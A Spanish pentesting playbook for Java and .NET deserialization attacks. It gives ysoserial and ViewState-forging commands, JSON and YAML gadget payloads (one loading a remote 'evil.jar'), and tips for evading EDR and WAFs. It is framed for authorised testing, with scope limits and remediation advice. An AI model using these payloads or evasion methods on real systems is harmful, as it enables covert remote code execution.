---
tags:
  - Web/Red-Team
  - Deserializacion
  - Pentesting/Explotacion
  - Tipo/Playbook
Descripción: "El procedimiento de Java y .NET - confirmar alcance antes de construir, el orden runtime → sink → formatter → gadget, el ViewState y qué hacer con un filtro delante"
Fecha de actualización: 2027-01-02
Nota previa: "[[17 - Arsenal de deserialización en lenguajes compilados]]"
Nota siguiente: ""
Area: "[[Deserialización avanzada.base|Deserialización avanzada]]"
---

El [[15 - Playbook de deserialización|playbook de deserialización]] reconoce el formato y reparte por lenguaje; al llegar a Java o .NET se limita a decir «cadena de gadgets». Este es el procedimiento de esa rama, que es donde se va el tiempo de verdad: aquí no se escribe un payload, se **elige** uno entre decenas, y elegir mal produce un falso negativo indistinguible de un objetivo sano.

> [!important]+ Las tres reglas
> **1 · El orden es runtime → sink → formatter → gadget. Nunca al revés.** Disparar `CommonsCollections6` antes de saber la versión de `commons-collections` y del JDK es el error canónico del tema: <mark style="background: #FF5582A6;">la cadena falla, parece que no hay bug, y lo hay</mark>. Cada paso del orden restringe el siguiente y ninguno se puede saltar.
>
> **2 · La alcanzabilidad se prueba, no se deduce.** En Java con `URLDNS`, que solo usa clases del JRE y funciona sin un gadget explotable en el `classpath`. En .NET con un breakpoint en dnSpyEx sobre el `Deserialize`. Construir una cadena completa para descubrir después que tu input nunca llegaba al sink es el otro gran desperdicio.
>
> **3 · El momento en que lanzas `Runtime.exec` o `Process.Start` es el momento en que te ven.** El proceso de la aplicación engendrando un `cmd`, `powershell` o `sh` es la señal de EDR con mejor relación señal/ruido que existe. Si hay EDR, el sink es bytecode en proceso, no un comando.

```mermaid
flowchart TD
    S[Dato sospechoso o sink en código] --> FMT{Firma y runtime}
    FMT -->|rO0AB · AC ED · H4sI| J[Rama Java]
    FMT -->|AAEAAAD///// · __VIEWSTATE| N[Rama .NET]
    FMT -->|Sin firma visible| W[Whitebox: inventario de sinks]
    W --> J
    W --> N

    J --> J0[URLDNS: ¿llega el DNS?]
    J0 -->|No| JX[No hay alcance o no hay egress<br/>no descarta el bug]
    J0 -->|Sí| J1[GadgetProbe: classpath y versiones]
    J1 --> J2{¿Qué hay?}
    J2 -->|commons-collections 3.1-3.2.1| JA[CC6 portable · CC3 si exec está vetado]
    J2 -->|commons-beanutils| JB[BeanComparator → TemplatesImpl]
    J2 -->|collections4| JC[CC2 / CC4]
    J2 -->|Nada clásico| JD[Rama JNDI o formatos no nativos]

    N --> N1{¿Qué formatter?}
    N1 -->|LosFormatter / ObjectStateFormatter| NA[ViewState: primero la machineKey]
    N1 -->|BinaryFormatter y familia| NB[TypeConfuseDelegate]
    N1 -->|Json.NET con TypeNameHandling| NC[ObjectDataProvider · ¿hay WPF?]
    N1 -->|XamlReader.Parse| ND[ObjectDataProvider / TextFormattingRunProperties]

    JA --> F{¿Rebotado?}
    JB --> F
    JC --> F
    JD --> F
    NA --> F
    NB --> F
    NC --> F
    ND --> F
    F -->|REJECTED / ForbiddenClass| FA[Filtro: JRMPClient, otro formatter,<br/>gadget en clase permitida] --> F
    F -->|Firma de WAF| FB[gzip, base64 anidado, trocear] --> F
    F -->|Ejecuta| R[Triaje y reporte]
```

# Señales

| Lo que ves | Lo que significa | Qué haces |
| - | - | - |
| `AC ED 00 05` en hex · `rO0AB` en Base64 | Objeto Java serializado, y casi siempre un `readObject` esperándolo | `URLDNS` contra ese punto |
| `H4sIAAAA…` | Stream Java envuelto en gzip | Descomprime antes de analizar; y recuerda que el gzip también sirve de evasión |
| `00 01 00 00 00 FF FF FF FF` · `AAEAAAD/////` | `BinaryFormatter` de .NET | Rama .NET; `TypeConfuseDelegate` es el gadget natural |
| `__VIEWSTATE` + `__VIEWSTATEGENERATOR` en el HTML | `ObjectStateFormatter` — <mark style="background: #FFB86CA6;">sink alcanzable **por diseño**</mark>, sin segundo orden | Captura uno legítimo y pásalo por `blacklist3r` antes de nada |
| Una consulta **A/AAAA** a tu subdominio único tras `URLDNS` | `readObject` alcanzado: vulnerabilidad confirmada | Enumerar el `classpath`, no lanzar cadenas a ciegas |
| `ClassNotFoundException` | Esa clase **no está** en el `classpath` | Es el oráculo de GadgetProbe: úsalo, no lo descartes como error |
| `InvalidClassException` | El `serialVersionUID` no casa con la clase local | La clase existe pero con otra versión: reajusta, hay camino |
| `ForbiddenClassException` | XStream ≥ 1.4.18 con su allowlist por defecto | Busca un tipo re-añadido a mano, o cambia de sink |
| `filter status: REJECTED` · `ObjectInputFilter` en la traza | JEP 290 **activo** | Si es blacklist, `JRMPClient`; si es allow-list, gadget dentro de lo permitido |
| `InaccessibleObjectException` sobre `com.sun.org.apache.xalan…` | JPMS bloqueó la reflexión sobre el `TemplatesImpl` **del JDK** | Busca un **Xalan *shaded*** de la app (`org.apache.xalan.xsltc.trax`): fuera del módulo, sigue funcionando |
| `PlatformNotSupportedException` al deserializar | `BinaryFormatter` retirado → el runtime es **.NET 9+** | Deja de buscarlo: ve a `TypeNameHandling` y al ViewState |
| `BinaryFormatter` **funcionando** en .NET moderno | Alguien instaló el paquete de compatibilidad | <mark style="background: #FF5582A6;">Es un hallazgo por sí mismo</mark>, repórtalo aparte |
| `"$type":"…, PresentationFramework"` en el tráfico | Json.NET con `TypeNameHandling` y WPF presente | `ObjectDataProvider` sobre `Json.Net` |
| `@type` en un cuerpo JSON | Fastjson con autotype | Probar `@type` es obligatorio, y comprobar si hay `safeMode` |
| `SecurityException: Tipo no permitido` | Hay `ISerializationBinder` con allow-list | Defensa parcial: busca **otro** helper de serialización de la misma app |
| En el log de ASP.NET: fallo de validación de MAC | Forjaste el ViewState **sin la clave correcta** | Para: cada intento es una alerta. Consigue la `machineKey` primero |
| `enableDefaultTyping()` · `@JsonTypeInfo(use = Id.CLASS)` sin validador | Jackson polimórfico | Sink vivo, y <mark style="background: #8000E1A6;">ningún `ObjectInputFilter` lo cubre</mark> |
| `yaml.load(` con el constructor por defecto · `XStream.fromXML` · `XamlReader.Parse` | Sinks que no son `readObject` ni `BinaryFormatter` | Inventario aparte: las defensas nativas no los tocan |
| `commons-collections` **3.2.2+** en el `classpath` | `InvokerTransformer` no serializable por defecto | Las cadenas CC 3.x están muertas salvo `enableUnsafeSerialization` |
| JDK **> 8u71** | `AnnotationInvocationHandler.readObject` cambió | CC1 y CC3 no arrancan: ve a CC6 (portable) |
| Puertos `1099`, `1098`, el T3 de WebLogic, el de administración de JBoss | Protocolos que mueven objetos serializados por diseño | Sink preautenticado clásico; mira también JMX e IIOP |
| El proceso `java`/`w3wp.exe`/`dotnet` engendra `cmd`/`powershell`/`sh` | Lo que el defensor ve de tu RCE | Si hay EDR, ya era tarde: el sink tenía que ser bytecode |

> [!danger]+ Control antes de disparar
> - **Un subdominio único por punto de inyección** en `URLDNS`, con un identificador del endpoint. Con un host compartido no sabes cuál resolvió, y un resolver corporativo que cachee colapsa varias pruebas en una.
> - **Nunca `-t` de ysoserial.net con un `-c` que no quieras ejecutar**: esa flag corre el payload **en tu propia máquina**.
> - **`--generator`, `--path` y `--apppath` tienen que coincidir** con la página objetivo: entran en el cálculo del MAC. Si no casan, el ViewState se rechaza y has generado un evento de fallo de validación para nada.
> - **Compila desde `master`.** La última release etiquetada de `ysoserial.net` es v1.36 (2023) y `ysoserial` lleva años casi congelado: los gadgets y fixes nuevos solo están en `master`.
> - **PoC no destructiva**: un callback DNS/HTTP o un `whoami`, nunca un comando que escriba o mate servicios. En Java, `Runtime.exec` sin shell no admite pipes ni redirecciones, así que lo que parece un comando inocuo puede no comportarse como esperas.
> - **Antes de depurar un proceso en producción**, acuérdate de que dnSpyEx lo **suspende** en el breakpoint. Eso es una interrupción de servicio: hazlo contra una réplica, o pacta la ventana.

# 0 · Reconocer qué tienes delante

Dos preguntas antes de tocar nada, y las dos son baratas.

**¿Hay dato serializado en el tráfico?** Busca las firmas de la tabla en cookies, campos ocultos, parámetros y cabeceras. Si no hay ninguna, no concluyas nada: el sink puede ser un protocolo (RMI, JMX, T3, JMS) o de segundo orden (el blob viene de BBDD, de una caché o de la sesión persistida, escrito por un usuario en otro momento). Ese último es el que más se escapa.

**¿Qué runtime?** Es la pregunta que descarta media rama de golpe:

| Runtime | Qué está vivo | Qué es perder el tiempo |
| - | - | - |
| JDK ≤ 8u71 | Todas las CC, incluidas CC1/CC3 | — |
| JDK 8u121+ | `ObjectInputFilter` **existe**, pero sin filtro por defecto | Asumir que está configurado |
| JDK 8u191+ | JNDI con gadget **local** (`BeanFactory`, `javaSerializedData`) | La codebase remota: `trustURLCodebase=false` |
| JDK 9–21 (JPMS) | `TemplatesImpl` de una **copia *shaded*** de Xalan | Dar por muerto el gadget porque hay módulos |
| .NET Framework 4.x | Todo: `BinaryFormatter`, ViewState, `ObjectDataProvider` | — |
| .NET 9+ | `TypeNameHandling` de Json.NET | Buscar `BinaryFormatter` |
| .NET Core/5+ en **Linux** | `TypeConfuseDelegate` y gadgets sin WPF | `ObjectDataProvider`: no hay `PresentationFramework` |

<mark style="background: #ADCCFFA6;">El default de JEP 290 es «sin filtro»</mark>: una JVM recién instalada deserializa cualquier cosa. No supongas que hay filtro, y tampoco supongas que no lo hay — compruébalo con lo que devuelve el primer intento.

# 1 · Confirmar alcance — el paso que nadie debería saltarse

**En Java: `URLDNS`.** Es la sonda perfecta porque solo usa `HashMap` y `java.net.URL`, presentes en cualquier JVM, y su efecto es observable aunque el endpoint sea mudo. El mecanismo: `HashMap.readObject()` recalcula el hash de cada clave, `URL.hashCode()` no está precalculado y resuelve el host para computarlo → consulta DNS desde la víctima.

```shell-session
$ java -jar ysoserial.jar URLDNS "http://login-cookie.abcd1234.oastify.com" > p.bin
$ base64 -w0 p.bin
```

Interpreta así: **llega el DNS** → `readObject` alcanzado, hay vulnerabilidad y toca enumerar. **No llega** → puede ser que tu input no alcance un `readObject`, que el egress DNS esté filtrado o que el formato no sea el esperado; <mark style="background: #FFB8EBA6;">por sí solo no descarta el bug</mark>, y entonces el plan B es un gadget cuyo efecto se vea por otra vía (un error distinto, un tiempo, un fichero).

**En .NET: el breakpoint.** Aquí la ventaja es estructural — CIL conserva nombres y tipos, así que un decompilador devuelve algo casi igual al fuente. Adjunta dnSpyEx a `w3wp.exe` (IIS/Framework) o al ejecutable de Kestrel, pon un breakpoint en la línea del `Deserialize`/`ReadObject`, manda un blob benigno y mira si salta. Que salte **es** la prueba de alcanzabilidad: lo único que queda es la cadena, no averiguar si el camino existe. Y con *edit-and-continue* iteras el payload sin reiniciar el proceso.

# 2 · Rama Java — enumerar antes de elegir

`GadgetProbe` responde la pregunta que hace falta para elegir cadena: **qué clases y qué versiones hay en el `classpath`**. Envía objetos que referencian un nombre de clase concreto y distingue por canal lateral si existe (la deserialización progresa) o no (`ClassNotFoundException`). Con una wordlist de clases testigo —`commons-collections` 3.1 frente a 3.2.2, Spring, `commons-beanutils`, Groovy— se reconstruye el inventario. Está abandonada desde 2021 y su wordlist envejece; la alternativa mantenida es `Java-Deserialization-Scanner` dentro de Burp.

Con el inventario, la tabla de decisión:

| Lo que hay | Cadena | Por qué esa |
| - | - | - |
| CC 3.1–3.2.1, JDK cualquiera | **CC6** | La más portable: kick-off `HashSet`/`HashMap` → `TiedMapEntry.hashCode` → `LazyMap.get`, clases del JRE que nunca cambiaron |
| CC 3.1–3.2.1 y `exec` vetado por blacklist o EDR | **CC3** | Mismo origen, sink de **bytecode** vía `TrAXFilter` → `TemplatesImpl` |
| CC 3.1–3.2.1 y JDK ≤ 8u71 | CC1 | Solo aquí: su kick-off es `AnnotationInvocationHandler`, que cambió en 8u72 |
| `commons-collections4` 4.0 | CC2 / CC4 | Paquete distinto (`collections4`), no recibió la mitigación de 3.2.2 |
| `commons-beanutils`, **sin** Commons-Collections | `BeanComparator` | Su getter `outputProperties` llega solo a `TemplatesImpl`: basta esta librería para RCE |
| Nada clásico | JNDI o formato no nativo | Saltar al paso 3 o al 4 |

## Elegir el sink: comando o bytecode

`Runtime.exec` es directo y ruidoso. `TemplatesImpl` carga **bytecode arbitrario** con `defineClass()` y lo instancia: Java puro dentro de la JVM, sin que aparezca `exec` en la cadena y <mark style="background: #8000E1A6;">sin proceso hijo que delate</mark>. Su clase maliciosa extiende `AbstractTranslet` y pone el payload en el constructor o en un bloque `static`.

La decisión, en una línea: **si hay EDR o blacklist de comandos, bytecode; si necesitas algo más que un comando (un socket, persistencia en memoria), bytecode; si el host no tiene shell útil, bytecode.** El coste es un payload más grande y depender de que exista un gadget que llame a `newTransformer()`.

# 3 · Rama Java-B — los formatos que ningún filtro cubre

Es el hueco que más veces deja explotable a un equipo que cree haber cerrado el tema. <mark style="background: #FF5582A6;">JEP 290 filtra `ObjectInputStream` y nada más</mark>: Jackson, Fastjson, XStream, SnakeYAML y Kryo instancian por su cuenta y un `jdk.serialFilter` perfecto no los toca.

| Librería | Qué probar | Estado que hay que verificar |
| - | - | - |
| **Jackson** | `["com.sun.rowset.JdbcRowSetImpl", {"dataSourceName":"ldap://…","autoCommit":true}]` | `enableDefaultTyping()` (deprecado en 2.10) o `@JsonTypeInfo(use=Id.CLASS)` sin `PolymorphicTypeValidator` |
| **Fastjson** | `{"@type":"com.sun.rowset.JdbcRowSetImpl",…}` | Si hay `safeMode`, `@type` está desactivado del todo; `fastjson2` reconstruyó el modelo |
| **XStream** | `java.beans.EventHandler` o `ProcessBuilder` dentro de `sorted-set`/`map` | Allowlist por defecto desde 1.4.18; antes de esa versión, cualquier tipo |
| **SnakeYAML** | `!!javax.script.ScriptEngineManager [!!java.net.URLClassLoader [[!!java.net.URL ["http://…/evil.jar"]]]]` | 2.0 endureció el default; confírmalo contra **la versión concreta**, no contra la fama de la librería |

El denominador común es el *type handling* polimórfico: para reconstruir un objeto de tipo desconocido, la librería deja que **el dato diga qué clase instanciar**. Controlar ese dato es controlar la clase, y de ahí a `TemplatesImpl` o a `JdbcRowSetImpl` hay un paso.

# 4 · Rama Java-C — JNDI

`InitialContext.lookup(entrada_usuario)` es un sink de RCE equivalente a `Runtime.exec`, y es la cola de muchas cadenas. La mecánica: si el servicio de directorio devuelve una `Reference` con `javaCodeBase` + `javaFactory`, el cliente **descarga esa clase y la instancia**.

Eso se cerró por defecto —RMI en 8u121, LDAP en 8u191—, pero el ataque no murió: <mark style="background: #FFB86CA6;">el atacante deja de servir una clase remota y pasa a usar gadgets ya presentes en la víctima</mark>. Las dos vías que sobreviven a `trustURLCodebase=false`:

- **`org.apache.naming.factory.BeanFactory`** (Tomcat): el LDAP devuelve una `Reference` a esa factory **local**, con una propiedad que lleva una expresión EL. Se instancia y se evalúa → RCE. Es lo que mantuvo Log4Shell explotable en JDK parcheados.
- **`javaSerializedData`**: el LDAP responde con un objeto serializado y el cliente lo deserializa → vuelta al paso 2 con una cadena local.

La pregunta correcta ante un `lookup` alcanzable no es «¿qué JDK?» sino **«¿qué gadgets locales hay?»**. `marshalsec` levanta los servidores LDAP/RMI que sirven cualquiera de las dos cosas.

# 5 · Rama .NET — del sink al gadget, en ese orden

El flujo correcto es el inverso del intuitivo: <mark style="background: #ADCCFFA6;">el sink decide el formatter, y el formatter decide el gadget</mark>. Primero se localiza el sink en el código decompilado:

```text
.Deserialize(                          → BinaryFormatter, NetDataContract, Soap, JavaScriptSerializer
.ReadObject(                           → DataContractSerializer / NetDataContractSerializer
LosFormatter · ObjectStateFormatter    → ViewState y Altserialization
TypeNameHandling                       → Json.NET polimórfico (suele estar centralizado en un helper)
JavaScriptTypeResolver                 → JavaScriptSerializer peligroso
XamlReader.Parse                       → sink de XAML
```

Encontrar `TypeNameHandling` en un helper global implica que **todos** los endpoints que lo usan son candidatos: es el hallazgo con mejor retorno en .NET moderno. Después se traza el taint hacia atrás hasta la entrada no confiable y se anota **qué rol hace falta** para alcanzar el sink, porque eso decide la severidad.

Y entonces, la matriz:

| Gadget | Formatters | Requisito | Cuándo es la opción |
| - | - | - | - |
| `ObjectDataProvider` | `Json.Net`, `Xaml`, `SoapFormatter`, `LosFormatter`, `DataContractSerializer` | `PresentationFramework` (WPF) | El versátil: invoca **cualquier** método. Primera opción con Json.NET y XAML |
| `TypeConfuseDelegate` | `BinaryFormatter`, `LosFormatter`, `NetDataContract`, `SoapFormatter` | Formatter binario que serialice delegados | Cuando no hay WPF, o el sink es binario |
| `WindowsIdentity` | `Json.Net` | — | El clásico de `TypeNameHandling`, muy visto en writeups |
| `TextFormattingRunProperties` | `LosFormatter`, `Xaml` | Sink XAML | La familia de CVEs de SharePoint |

`ObjectDataProvider` funciona porque invoca el método **en cuanto se le asignan las propiedades**, no cuando la UI lo pide: basta que la deserialización rellene `ObjectType`, `MethodName` y `MethodParameters`. `TypeConfuseDelegate` funciona porque un `MulticastDelegate` serializa su lista de invocación sin validar coherencia de firmas, y un `SortedSet` reconstruido **se reordena solo**, invocando el comparador confundido.

# 6 · Rama .NET-B — ViewState, el que cae en real

Es la deserialización .NET que aparece en engagements, no en labs: Web Forms sigue bajo muchísima aplicación corporativa y el `__VIEWSTATE` vuelve al servidor en cada *postback*. Todo el ataque se reduce a **conseguir la `machineKey`**, porque desde .NET 4.5 `ViewStateMac` está forzado y sin firma válida el servidor rechaza antes de deserializar.

Por orden de coste:

1. **`blacklist3r` contra un ViewState capturado.** Si la clave es conocida o viene por defecto en el producto, te la da y te ahorras todo lo demás. <mark style="background: #FF5582A6;">Siempre antes de buscar el `web.config`</mark>.
2. **Divulgación del `web.config`** vía LFI, traversal, source leak o backup (`.bak`, `.old`), o el propio decompilado si la clave está embebida.
3. **`ViewStateMac` desactivado** (apps pre-4.5, o un MAC roto como en CVE-2020-0688 de Exchange): ni siquiera hace falta la clave.

La clase «machineKey estática distribuida con el producto» sigue viva —`CVE-2025-53690` de Sitecore está en el KEV de CISA por exactamente eso, igual que pasó con Telerik—, así que comprueba siempre si el producto objetivo documenta o incluye una clave.

Con la clave, el plugin hace el resto:

```shell-session
$ ysoserial.exe -p ViewState -g TypeConfuseDelegate -c "<comando>" \
    --generator="CA0B0334" --validationkey="…" --validationalg="HMACSHA256" \
    --path="/vulnerable.aspx" --apppath="/"
```

> [!success]+ Por qué es además la RCE más silenciosa
> Con el `machineKey` correcto, el ViewState forjado **pasa la validación de firma**: no hay evento de fallo de MAC y para el servidor es un postback legítimo. La telemetría que existía para esto —«ViewState inválido»— nunca se dispara. Lo contrario también es cierto: <mark style="background: #8000E1A6;">cada intento sin la clave correcta es una alerta</mark>, así que forjar a ciegas es lo peor que puedes hacer aquí.

# 7 · Cuando algo rebota

| Diagnóstico | Qué es | Qué se hace |
| - | - | - |
| `filter status: REJECTED` con clases de gadget | `ObjectInputFilter` de **blacklist** | `JRMPClient`: el primer objeto lleva solo clases RMI del JRE, pasa el filtro, y el gadget real entra por la segunda conexión desde tu `JRMPListener` |
| `REJECTED` también con clases inocuas | Allow-list (`…;!*`) bien hecha | Gadget **dentro** de lo permitido, o cambiar de sink (formato no nativo, JNDI) |
| `ForbiddenClassException` | XStream con allowlist | Busca tipos re-añadidos a mano, o versión < 1.4.18 |
| `403`/`406` sin que la app reaccione | Firma de WAF sobre `rO0`/`AC ED`/`$type` | gzip del stream, Base64 anidado, trocear el envío. <mark style="background: #FFB8EBA6;">Esto cruza el WAF, no evita la telemetría del host</mark> |
| `SecurityException` de un binder en un endpoint | Defensa **parcial** | Busca otro helper de serialización de la misma app: en .NET la defensa es por formatter, no transversal |
| `InaccessibleObjectException` | JPMS | Xalan *shaded* de la aplicación, fuera del módulo del JDK |

Y el recordatorio que vale para las dos ramas: el descubrimiento de cadenas se está automatizando (17 cadenas confirmadas en dos días con un agente de IA en marzo de 2026, seis posiblemente nuevas, una de ellas evadiendo JPMS en JDK 21). <mark style="background: #FFB86CA6;">Un `classpath` «limpio» según ysoserial puede tener cadenas aún no publicadas</mark>, y una blacklist envejece más rápido que nunca.

# 8 · Triaje y reporte

La severidad de una deserialización alcanzable es casi siempre **crítica**, así que el trabajo del informe no es justificarla sino **acreditarla sin daño** y dejar claro qué hace falta para remediarla.

- **PoC mínima**: el callback de `URLDNS` (o el breakpoint, en .NET) acredita alcance; un `whoami` con salida OOB acredita ejecución. No hace falta más.
- **Condición de acceso**: anónimo, autenticado o admin. Es lo que diferencia un crítico preautenticado de un alto.
- **El hallazgo subyacente**, que suele quedarse fuera: un `BinaryFormatter` resucitado con el paquete de compatibilidad, una `machineKey` embebida en el repositorio o en la imagen de contenedor, un `jdk.serialFilter` ausente, un binder presente en un endpoint y ausente en otro.
- **La remediación correcta**, no la intuitiva. <mark style="background: #FF5582A6;">Comprobar el tipo después de deserializar no sirve</mark>: cuando tienes el objeto, el grafo ya se reconstruyó y la cadena ya disparó. Y firmar el blob protege la integridad, no la deserialización: si la clave se filtra, vuelve a ser RCE. Lo que funciona está en [[08 - Defensa en Java - ObjectInputFilter, JEP 290 y sus límites]] y [[15 - Defensa en .NET - TypeNameHandling y SerializationBinder]]: no deserializar datos no confiables con un formatter que acepte el tipo en el dato, y si hay que mantenerlo, allow-list en **cada** punto de entrada —RMI, JMX, HTTP, colas—, no solo en el obvio.

## Límites de alcance

- `Runtime.exec`/`Process.Start` en producción deja un proceso hijo y, con EDR, una alerta con tu payload adjunto. Pacta la ventana o usa el sink en proceso.
- Depurar con dnSpyEx **suspende el proceso** en el breakpoint: eso es una interrupción de servicio.
- Forjar ViewState sin la clave correcta genera un evento de fallo de MAC por intento. No se fuzzea.
- Las bombas de deserialización (grafos con profundidad o referencias desmesuradas) son DoS, no PoC. `maxdepth`/`maxrefs` existen justamente por ellas.
- El sink de bytecode permite cargar lo que quieras en el proceso. Lo que cargues tiene que caber en el alcance escrito.

# Criterio de abandono

1. `URLDNS` no produce DNS desde **ningún** punto de inyección y tampoco hay sink en código (whitebox hecho): no hay `readObject` alcanzable.
2. Llega el DNS, pero GadgetProbe no encuentra ninguna librería gadget-capaz y el filtro rechaza también las clases del JRE útiles para `JRMPClient`.
3. El `classpath` tiene `commons-collections` ≥ 3.2.2, sin `commons-beanutils`, sin `collections4`, sin Groovy y sin Spring explotable, y no hay `lookup` ni formato no nativo alcanzable.
4. El runtime es .NET 9+, no hay `TypeNameHandling` distinto de `None` en ningún helper, no hay ViewState y no hay XAML parseado desde entrada.
5. Hay ViewState pero la `machineKey` no aparece por ninguna vía —`blacklist3r` en blanco, sin `web.config`, sin backup, MAC activo— y el producto no distribuye clave por defecto.
6. Hay un binder o filtro de **allow-list** correcto en todos los sinks inventariados y ninguna clase permitida tiene cadena conocida.
7. El sink existe y es alcanzable, pero solo con un rol que no puedes obtener y que está fuera del alcance acordado. Eso **no** es abandono: es un hallazgo condicionado, y se reporta como tal.
8. La ventana de prueba no da para reconstruir la cadena a mano y las herramientas no traen ninguna aplicable. Documenta el alcance confirmado con el callback y déjalo escrito: otro con más tiempo lo cierra.

> [!info]+ El sub-tema completo
> **Java: del formato al RCE** · [[00 - Serialización en Java y el flujo readObject]] · [[01 - El modelo de gadget chain - de readObject a RCE]] · [[02 - URLDNS - la sonda ciega de deserialización Java]] · [[03 - Commons-Collections paso a paso]] · [[04 - TemplatesImpl y la ejecución de bytecode]] · [[05 - JNDI injection y la familia Log4Shell]] · [[06 - Formatos no nativos - Jackson, Fastjson, XStream y SnakeYAML]] · [[07 - ysoserial y GadgetProbe por dentro]] · [[08 - Defensa en Java - ObjectInputFilter, JEP 290 y sus límites]]
> **.NET: del formatter al gadget** · [[09 - Serialización en .NET - formatters y decompilación]] · [[10 - Identificar y depurar deserialización en .NET]] · [[11 - El gadget ObjectDataProvider]] · [[12 - El gadget TypeConfuseDelegate y BinaryFormatter]] · [[13 - ViewState de ASP.NET de punta a punta]] · [[14 - ysoserial.net por dentro]] · [[15 - Defensa en .NET - TypeNameHandling y SerializationBinder]]
> **Las dos caras del oficio** · [[16 - Detección y evasión en deserialización de lenguajes compilados]] · [[17 - Arsenal de deserialización en lenguajes compilados]]
> **Transversales** · [[15 - Playbook de deserialización|Playbook de deserialización (PHP/Python)]] · [[02 - Code review - alcance, priorización y lectura|Code review]] · [[14 - Arsenal de herramientas de deserialización|Arsenal general]]
